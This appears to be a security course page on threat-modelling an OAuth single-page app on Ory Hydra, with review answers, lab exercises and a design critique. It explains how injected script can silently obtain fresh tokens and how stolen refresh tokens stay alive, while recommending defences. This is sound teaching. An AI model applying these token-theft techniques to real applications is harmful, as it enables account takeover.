1. Why does Hydra offer `skip=true` for the consent in the hidden-iframe flow, and why does that not help here?
2. In step 5, the SPA's refresh failed and Mallory's step-4 token was revoked. Which RFC 10017 scenario would not have been stopped by this, and why?
3. What did the administrator's call in step 6 do that the SPA's own revocation did not?
4. Which RFC 10017 refresh token rule does Hydra v26.2.0 break, and what compensates for it in your deployment?
5. Why is CORS on the token endpoint still worth configuring strictly, given that it did not stop step 4?
6. Name two controls that reduce T3 and one that eliminates it.

> [!success]- Answers
> 1. Hydra offers to skip consent for a public client only when its redirect URI is HTTPS, or plain HTTP to a `localhost` name or loopback address, treating that as proof of client identity (RFC 8252 §8.6), and Asha had already consented with `remember: true`. The proof assumes only the real client can receive the redirect, but the injected script runs in the same origin as the redirect URI, so it receives the code.
> 2. Persistent token theft (§5.1.2), where the attacker keeps taking the newest tokens and can stop the SPA from using its refresh token, so no reuse is ever detected. The silent-flow scenario (§5.1.3) is also unaffected, because it creates a separate grant.
> 3. It revoked every consent session for Asha and `spa`, which revoked all tokens of every grant for that pair, including the silently obtained grant the SPA never knew about. The SPA could only revoke the one refresh token it held.
> 4. RFC 10017 §6.3.2.3 says a rotated refresh token must not outlive the initial one; Hydra moves the expiry forward on each rotation (step 6). Compensate with a short per-client refresh token lifespan (bounding idle time) and revocation of consent sessions at logout, disablement and password change (bounding total time).
> 5. It stops *other websites* from reading token responses in the user's browser, so a page on `evil.example` cannot run token exchanges or refreshes with the user's help and read the results. It just is not a defence against non-browser callers.
> 6. Reduce: a strict CSP with nonces and SRI (keeps script out), short Hydra login sessions (`remember_for`) and consent revocation at logout (limits how long a silent grant lives). Eliminate: move tokens out of the browser with a BFF, which is a confidential client, so a code obtained in the browser cannot be exchanged without the BFF's credential.

## Exercises

1. Add a nonce-based `Content-Security-Policy` header to the SPA's pages in `kit/main.go` and rerun. Which `[evil.example]` lines disappear? What does Chrome log instead?
2. Change the login UI's `remember_for` from 3600 to 5 seconds, add a `sleep 6` before step 2 in `run.sh`, and rerun. What does the iframe flow get from Hydra now, and what does the payload send?
3. Remove `offline_access` from the client's scope and from the SPA's request. Which steps of `mallory.py` fail, and which attack still gives Mallory an hour of API access?
4. Set a per-client `refresh_token_grant_refresh_token_lifespan` of 10 minutes with `PUT /admin/clients/spa/lifespans`, and extend `mallory.py` to report the new expiry after a refresh. Does Mallory's grant now end on its own?
5. Sketch the same system as a BFF following [[06 - Threat Model - Backend for Frontend]], and mark which of T1 to T15 remain.

## What changed in your mental model?

Before: an SPA is a client like any other, and storing its tokens carefully (memory instead of `localStorage`, rotation, PKCE) makes it safe. After: for a browser-only client, the origin *is* the client, and anything that runs script in that origin can ask the authorization server for its own tokens, with the user's existing session and remembered consent doing the authorization. Token storage choices change what an attacker can steal, not what an attacker can obtain. The real decisions are architectural (should tokens be in the browser at all?) and operational (how long can a grant obtained this way live, and who revokes it?).

## Can you explain this to a teammate?

A teammate has moved the SPA's tokens from `localStorage` into a Web Worker and says the XSS finding from the last pentest is closed. Using step 2 of the demo, explain in two minutes why it is not, and what you would propose instead.

## Red-team this design

> The Invoices SPA is a public client with PKCE. It keeps the access token in memory and the refresh token in `IndexedDB` so that users stay signed in for 90 days. Hydra's refresh token lifetime for the client is set to 2160 hours. The SPA loads a support chat widget from a third-party CDN without SRI. Logout clears memory and `IndexedDB`. The consent app auto-accepts whenever Hydra says `skip`, and Hydra's public CORS is enabled with an empty `allowed_origins` list "because the origins list kept breaking preview deployments". The SPA handles personal data of customers.

What can go wrong?

> [!success]- Discussion
> - **Architecture:** a browser-only client handling personal data, which RFC 10017 §6.3.4.3 says not to build. A BFF removes most of what follows.
> - **Third-party widget without SRI (T5):** if the CDN or widget is compromised, every user runs the attacker's script: T1, T2 and T3 at scale.
> - **Refresh token in IndexedDB with a 90-day lifetime (T1, T2, T7):** readable by injected script and by malware from the profile; with Hydra's sliding expiry, a thief who refreshes regularly keeps access forever.
> - **Logout that only clears storage (T8):** the refresh token stays valid at Hydra, and any silently obtained grant is untouched. Revoke consent sessions through the admin API at logout.
> - **Auto-accept on `skip`:** that is exactly what made the silent flow in step 2 work. It is also what most login UIs do; the compensating controls are short Hydra sessions and grant revocation.
> - **Empty CORS origin list:** Hydra then allows every origin to read token endpoint responses ([[05 - CORS]]), so any website Asha visits can drive token requests in her browser and read the results. Use explicit origins, including a pattern for preview deployments if needed.
> - **Better design:** a BFF at `app.example.com` as a confidential client with an `HttpOnly` session cookie, a strict CSP with SRI for any third-party script, short Hydra sessions, consent revocation at logout, and explicit CORS origins.

## Common interview and system-design question

*"How do you secure OAuth tokens in a single-page app?"* A strong answer starts by questioning the premise: RFC 10017 recommends a BFF for anything sensitive, because malicious JavaScript can not only steal stored tokens but also run its own silent authorization flow and obtain fresh ones, and no in-browser storage choice prevents that. If the SPA must be a public client, the answer lists PKCE enforced at the authorization server, exact redirect URIs, strict CSP and SRI, short access tokens, refresh token rotation with an absolute lifetime cap, revocation tied to logout, explicit CORS origins, and minimal scopes and audiences. Strong candidates explain that CORS does not stop a server holding a stolen refresh token, that rotation detects only the simplest theft, and that DPoP protects stored tokens but not freshly obtained ones.

## What to build next

Do exercise 1: watching a nonce CSP stop the same payload is the most convincing argument for investing in script injection defences. Then compare with the native app case, where the client is again public but the boundaries are drawn by the operating system instead of the browser.

**Next:** [[05 - Threat Model - Mobile Apps]]
